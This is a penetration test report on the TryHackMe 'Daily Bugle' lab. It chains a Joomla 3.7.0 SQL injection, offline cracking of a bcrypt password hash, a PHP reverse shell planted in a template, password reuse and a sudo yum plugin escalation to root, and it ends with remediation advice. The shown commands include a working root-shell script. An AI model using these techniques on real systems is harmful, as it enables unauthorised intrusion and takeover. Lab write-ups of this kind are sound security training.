# PENETRATION TEST REPORT: Daily Bugle

[![Platform: TryHackMe](https://img.shields.io/badge/Platform-TryHackMe-red?logo=tryhackme&logoColor=white)](https://tryhackme.com)
[![Room: Daily Bugle](https://img.shields.io/badge/Room-Daily%20Bugle-blue)](https://tryhackme.com/room/dailybugle)
[![Difficulty: Hard](https://img.shields.io/badge/Difficulty-Hard-orange)](#)
[![Methodology: PTES](https://img.shields.io/badge/Methodology-PTES-blue)](#)
[![Status: Completed](https://img.shields.io/badge/Status-Completed-success)](#)

**Platform:** [TryHackMe](https://tryhackme.com)  
**Room:** [Daily Bugle](https://tryhackme.com/room/dailybugle)  
**Difficulty:** Hard  
**Date:** 28.11.2026  
**Version:** 1.0  
**Author:** [fondgard](https://github.com/fondgard)  

**[Download Original PDF: PENETRATION TEST REPORT_ DAILY BUGLE.pdf](./PENETRATION%20TEST%20REPORT_%20DAILY%20BUGLE.pdf)**

> **DISCLAIMER:**  
> This report is a penetration testing case study conducted against the "Daily Bugle" machine within an isolated lab environment ([TryHackMe](https://tryhackme.com/room/dailybugle)) strictly for educational, security research, and assessment purposes. All active reconnaissance, vulnerability exploitation, credential recovery, and privilege escalation actions were performed within the authorized scope and rules of engagement.

---

## Contents
- [1. Executive Summary](#1-executive-summary)
- [2. Scope and Rules of Engagement](#2-scope-and-rules-of-engagement)
- [3. Vulnerability Summary](#3-vulnerability-summary)
- [4. Technical Walkthrough](#4-technical-walkthrough)
  - [4.1. Information Gathering](#41-information-gathering)
  - [4.2. Initial Access](#42-initial-access)
  - [4.3. Escalation to Local User Account](#43-escalation-to-local-user-account)
  - [4.4. Privilege Escalation](#44-privilege-escalation)
- [5. Recommendations](#5-recommendations)
- [6. Conclusion](#6-conclusion)
- [7. Glossary](#7-glossary)

---

## 1. Executive Summary

On 28.11.2026, a security assessment was conducted against the "Daily Bugle" server environment to evaluate its resistance to external attacks and identify weaknesses that could put the system and its data at risk. The assessment identified six security issues (one critical, four high, and one medium severity): outdated software exposing version details, a critical flaw in the website's content management system (CMS), a weak administrator password, the ability to alter website code from the admin panel, shared passwords with weak file and database protections between the database and the operating system, and overly broad administrative permissions on the server.

By combining these weaknesses, an external attacker without any prior account or credentials could take complete control of the server. In a real-world scenario, this level of access would allow an attacker to disrupt website availability, alter or destroy data, and access stored user account information, creating potential data protection and regulatory risks (such as under GDPR). Immediate priority should be given to updating the outdated software stack, enforcing strong unique passwords with multi-factor authentication, restricting file and database permissions, and removing unnecessary administrative privileges.

## 2. Scope and Rules of Engagement

* **Target IP:** 10.112.129.69
* **Tester VPN IP:** 192.168.137.57
* **Scope:** Network port and service enumeration, web application testing, local account escalation, and root privilege escalation.
* **Methodology:** PTES (Penetration Testing Execution Standard).
* **Assessment Type:** Black-box (no prior credentials or internal architecture details were provided).
* **Authorization & Environment:** Conducted in an isolated, intentionally vulnerable TryHackMe training lab environment ("Daily Bugle") authorized for educational penetration testing.
* **Testing Window:** 28.11.2026.
* **Constraints:** No Denial-of-Service (DoS) testing or destructive actions beyond proof-of-compromise verification (`user.txt` and `root.txt`).
* **Data Protection & Privacy:** All accounts, credentials, and files in the target environment are synthetic lab data; no real personal data (GDPR scope) was accessed or processed.
* **Document Classification:** TLP:CLEAR (suitable for unrestricted educational and public distribution).

## 3. Vulnerability Summary

| ID | Vulnerability | Risk Level | CVSS v3.1 Score | Status |
| :--- | :--- | :--- | :--- | :--- |
| **VULN-01** | Unauthenticated SQL Injection in Joomla! CMS (CVE-2017-8917) | Critical | 9.8 | Exploited |
| **VULN-02** | Weak Administrative Password in Joomla! CMS | High | 8.1 | Exploited |
| **VULN-03** | Unrestricted PHP Template Editing Leading to RCE | High | 7.2 | Exploited |
| **VULN-04** | Excessive Database Privileges, Insecure File Permissions, and Password Reuse | High | 7.8 | Exploited |
| **VULN-05** | Insecure Sudo Privileges for Yum Package Manager | High | 7.8 | Exploited |
| **VULN-06** | Outdated Software Stack and Version Disclosure | Medium | 5.3 | Identified |

## 4. Technical Walkthrough

### 4.1. Information Gathering

Port and service enumeration was performed against 10.112.129.69 using Nmap covering the default top 1,000 TCP ports (full TCP/UDP port scans were not performed during this initial scan) and included OS detection (`-O`), though the CentOS environment was identified primarily via the Apache service banner.

```shell
nmap -sC -sV -O 10.112.129.69
```

The scan identified three exposed services:
* 22/tcp open ssh - OpenSSH 7.4 (protocol 2.0)
* 80/tcp open http - Apache httpd 2.4.6 (CentOS), PHP 5.6.40, Joomla!
* 3306/tcp open mysql - MariaDB 10.3.23 or earlier (connection rejected; remote host not permitted to connect)

Accessing the HTTP service on port 80 returned the Daily Bugle home page (see Figure 1).

![Figure 1](images/figure1.png "Daily Bugle home page")   
*Figure 1. Daily Bugle home page*

Directory enumeration was conducted against the web server using Gobuster with the `common.txt` wordlist.

```shell
gobuster dir -u http://10.112.129.69 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt
```

Gobuster identified several directories returning HTTP 301 redirects, including `/administrator`, `/components`, and `/templates`, as well as files returning HTTP 200 such as `README.txt` and `configuration.php` (with `configuration.php` returning an empty response body because PHP files are executed server-side rather than served as plaintext). Inspecting `README.txt` confirmed that the site was running the Joomla! CMS version 3.7. The exact patch version was then confirmed by reading the XML manifest in the `/administrator` directory:

```shell
curl -s http://10.112.129.69/administrator/manifests/files/joomla.xml | grep version
```

This command returned version 3.7.0. Searching [Exploit Database](https://www.exploit-db.com/) with searchsploit using the query `searchsploit joomla 3.7.0` identified CVE-2017-8917, an unauthenticated SQL injection vulnerability affecting the `com_fields` component in Joomla! 3.7.0.

### 4.2. Initial Access

The CVE-2017-8917 SQL injection vulnerability was exploited using `joomblah.py`, a publicly available Python 2 proof-of-concept script, to extract administrative account details and password hashes from the database (see Figure 2).

```shell
python2 joomblah.py http://10.112.129.69
```

![Figure 2](images/figure2.png "Extracting administrator credentials with joomblah.py")   
*Figure 2. Extracting administrator credentials with joomblah.py*

The script extracted the Super User account `jonah` (`jonah@tryhackme.com`) and its bcrypt password hash from the `fb9j5_users` database table. The hash was saved to `john.hash`, and an offline dictionary attack was run using John the Ripper with `/usr/share/wordlists/rockyou.txt`:

```shell
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt john.hash
```

John the Ripper recovered the plaintext password for the `jonah` account (see Figure 3).

![Figure 3](images/figure3.png "Password recovery using John the Ripper")   
*Figure 3. Password recovery using John the Ripper*

The recovered credentials were used to log in to the Joomla! administrative panel at `/administrator/`. Administrative access permitted modification of template source files through Extensions - Templates - Templates. The `error.php` file inside the `beez3` template was replaced with a [PentestMonkey PHP reverse shell](https://pentestmonkey.net/tools/web-shells/php-reverse-shell) payload configured to connect back to `192.168.137.57:1234` (see Figure 4).

![Figure 4](images/figure4.png "Modifying error.php in the beez3 template")   
*Figure 4. Modifying error.php in the beez3 template*

A Netcat listener was started on the testing host, and the payload was triggered by requesting `http://10.112.129.69/templates/beez3/error.php`, establishing a reverse shell session (see Figure 5).

```shell
nc -lnvp 1234
```

![Figure 5](images/figure5.png "Reverse shell received in Netcat")   
*Figure 5. Reverse shell received in Netcat*

### 4.3. Escalation to Local User Account

The reverse shell ran under the `apache` service account (`uid=48`) on the host `dailybugle`, as verified through standard read-only local inspection commands checking user identity, system hostname, and directory permissions. Local enumeration identified a standard user account, `jjameson`, whose home directory (`/home/jjameson`) was verified to not be readable by `apache`. Further file system inspection located the Joomla! configuration file at `/var/www/html/configuration.php` (owned by `apache:apache` with world-readable `-rw-r--r--` permissions), allowing the `apache` account (and any other local user) to read the cleartext credentials for the MariaDB `root` database user.

Reusing this database password over SSH granted shell access as `jjameson` on 10.112.129.69. User-level compromise was verified by reading `/home/jjameson/user.txt` (see Figure 6).

```shell
ssh jjameson@10.112.129.69
```

![Figure 6](images/figure6.png "SSH access as jjameson and user.txt verification")   
*Figure 6. SSH access as jjameson and user.txt verification*

### 4.4. Privilege Escalation

Checking sudo privileges for the `jjameson` account revealed that it was permitted to execute the yum package manager as any user, including `root`, without a password:

```shell
sudo -l
(ALL) NOPASSWD: /usr/bin/yum
```

According to [GTFOBins](https://gtfobins.github.io/gtfobins/yum/), privileged execution of `yum` can be abused by loading a custom configuration file and Python plugin (see Figure 7).

![Figure 7](images/figure7.png "GTFOBins yum sudo privilege escalation entry (gtfobins.github.io)")   
*Figure 7. GTFOBins yum sudo privilege escalation entry (Source: gtfobins.github.io)*

A custom yum configuration and Python plugin were placed in a temporary directory and executed via `sudo` to spawn a root shell. This granted full administrative control over the host, confirmed by reading `/root/root.txt` (see Figure 8).

```shell
TF=$(mktemp -d)
cat >$TF/x<<EOF
[main]
plugins=1
pluginpath=$TF/
pluginconfpath=$TF/
EOF
cat >$TF/y.conf<<EOF
[main]
enabled=1
EOF
cat >$TF/y.py<<EOF
import os
import yum
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE
requires_api_version='2.1'
def init_hook(conduit):
    os.execl('/bin/sh', 'sh')
EOF
sudo yum -c $TF/x --enableplugin=y
```

![Figure 8](images/figure8.png "Privilege escalation to root via yum")   
*Figure 8. Privilege escalation to root via yum*

## 5. Recommendations

The following remediation measures address the identified findings:

### Application Security & Patch Management
* **Upgrade Outdated Software Components (VULN-01, VULN-06):** Update Joomla! from version 3.7.0 to the latest supported release to remediate CVE-2017-8917, and upgrade PHP 5.6.40, Apache httpd 2.4.6, OpenSSH 7.4, and MariaDB to currently supported versions receiving security updates.
* **Restrict Administrative Template Editing (VULN-03):** Restore `/var/www/html/templates/beez3/error.php` to its original state and prevent in-browser PHP file modification by setting template directories under `/var/www/html/templates/` to `root:root` ownership with permissions `755` for directories and `644` for files so the `apache` service account cannot overwrite template files. Note that removing write access for the `apache` account may prevent in-browser template updates through the Joomla! admin panel, so future template updates should be applied manually or via a deployment pipeline.
* **Remove Version-Disclosing Files (VULN-06):** Delete `/var/www/html/README.txt` and restrict external HTTP access to `/administrator/manifests/files/joomla.xml` and `/administrator/` using Apache access control directives in `/etc/httpd/conf/httpd.conf`.

### Authentication & Credential Management
* **Enforce Strong Administrative Passwords and MFA (VULN-02):** Replace the weak password for the Joomla! Super User account (`jonah`) with a strong, unique password and enable multi-factor authentication on `/administrator/`.
* **Eliminate Password Reuse and Rotate Credentials (VULN-04):** Rotate the passwords for the MariaDB `root` account and the local system user `jjameson` so that database and operating system accounts use distinct credentials.
* **Apply Least Privilege to Database Access (VULN-04):** Create a dedicated, non-root MariaDB account with privileges limited strictly to the Joomla! database, update `/var/www/html/configuration.php` accordingly, and set file permissions (`chown root:apache` and `chmod 640`) so the file is readable only by the web service and cannot be read by other local users or modified by `apache`.

### System & Privilege Hardening
* **Revoke Unrestricted Sudo Access to Yum (VULN-05):** Remove the `(ALL) NOPASSWD: /usr/bin/yum` entry for `jjameson` from `/etc/sudoers` or drop-in files under `/etc/sudoers.d/` using `visudo`, restricting package management to authorized system administrators with password authentication required. Additionally, remove the temporary directory containing the custom yum configuration and test plugin created during the assessment.

### Network & Service Hardening
* **Restrict Database Network Exposure (Defense-in-Depth):** Bind MariaDB exclusively to the loopback interface by setting `bind-address = 127.0.0.1` under the `[mysqld]` section in `/etc/my.cnf.d/server.cnf` (or `/etc/my.cnf` depending on configuration) and block external access to TCP port `3306` at the host firewall. Note that this is a defense-in-depth hardening measure since external MariaDB connections were already rejected during testing.
* **Harden SSH Access (VULN-04, Defense-in-Depth):** Enforce SSH key-based authentication on port `22` by setting `PasswordAuthentication no` in `/etc/ssh/sshd_config` to prevent password-reuse attacks against local user accounts.

## 6. Conclusion

The assessment of the "Daily Bugle" environment showed that an external attacker without prior authentication could obtain full root access on the host. Compromise was achieved through a chain of five exploited weaknesses (out of six identified findings): SQL injection in Joomla! 3.7.0 (CVE-2017-8917), a weak Super User password, writable PHP template files, password reuse between the MariaDB `root` account and the local user `jjameson`, and passwordless `sudo` access to `/usr/bin/yum`. Remediating the outdated software stack, enforcing strong unique credentials with least-privilege database and file permissions, locking down template directories, and removing the yum `sudo` rule will close these attack paths.

## 7. Glossary

* **bcrypt** - A cryptographic password-hashing function designed to be computationally slow in order to resist brute-force and dictionary attacks.
* **CVE (Common Vulnerabilities and Exposures)** - A standardized public identifier assigned to known cybersecurity vulnerabilities (such as `CVE-2017-8917`) to enable consistent tracking and remediation.
* **CVSS v3.1 (Common Vulnerability Scoring System)** - An open industry standard used to assess and communicate the severity of security vulnerabilities on a scale from 0.0 to 10.0.
* **CMS (Content Management System)** - A web application used to create and manage digital content, such as Joomla!.
* **Dictionary Attack** - An automated method used to recover passwords by systematically testing entries from a predefined wordlist (such as `rockyou.txt`) against an authentication endpoint or extracted password hash.
* **Defense-in-Depth** - A security strategy that applies multiple independent layers of controls so that if one safeguard fails, additional protections still reduce the risk of compromise.
* **GTFOBins** - A curated public reference list of legitimate Unix binaries that can be abused to bypass local security restrictions or escalate privileges when misconfigured (for example, via overly permissive `sudo` rules).
* **MFA (Multi-Factor Authentication)** - An authentication control requiring two or more independent verification factors (such as a password and a one-time code) before granting access.
* **NOPASSWD** - A `sudoers` configuration option that allows a user to run specified privileged commands via `sudo` without entering their password.
* **PTES (Penetration Testing Execution Standard)** - A widely recognized methodology that defines the phases and best practices for conducting a structured penetration test.
* **Privilege Escalation** - The process of exploiting a vulnerability, misconfiguration, or excessive permission (such as an insecure `sudo` rule) to gain higher-level access on a target system.
* **RCE (Remote Code Execution)** - A vulnerability or misconfiguration that allows an attacker to execute arbitrary code or operating system commands on a target machine.
* **Reverse Shell** - A remote session in which the target system initiates an outbound network connection back to the tester's listener, providing interactive command-line access.
* **SQL Injection (SQLi)** - A web security vulnerability that allows an attacker to interfere with database queries, enabling unauthorized extraction or modification of stored data.
* **SSH (Secure Shell)** - A cryptographic network protocol used for secure remote command-line login and administration.
